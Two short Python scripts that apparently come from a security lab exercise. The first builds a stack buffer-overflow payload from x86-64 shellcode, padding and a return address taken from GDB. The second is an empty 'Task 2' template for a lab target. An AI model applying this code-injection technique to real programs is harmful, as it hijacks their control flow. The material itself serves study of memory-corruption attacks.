
#!/usr/bin/env python3
import sys

# 16 bytes of x86-64 machine code
shellcode = bytes.fromhex(
    "bf 04 00 00 00 "
    "68 1f 1c 40 00 "
    "68 87 1a 40 00 "
    "c3"
)

# Stack buffer address observed in GDB
buffer_addr = 0x721000800fd0

payload = (
    shellcode
    + b"A" * 8
    + buffer_addr.to_bytes(8, byteorder="little")
)

sys.stdout.buffer.write(payload)
#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b""

sys.stdout.buffer.write(payload)
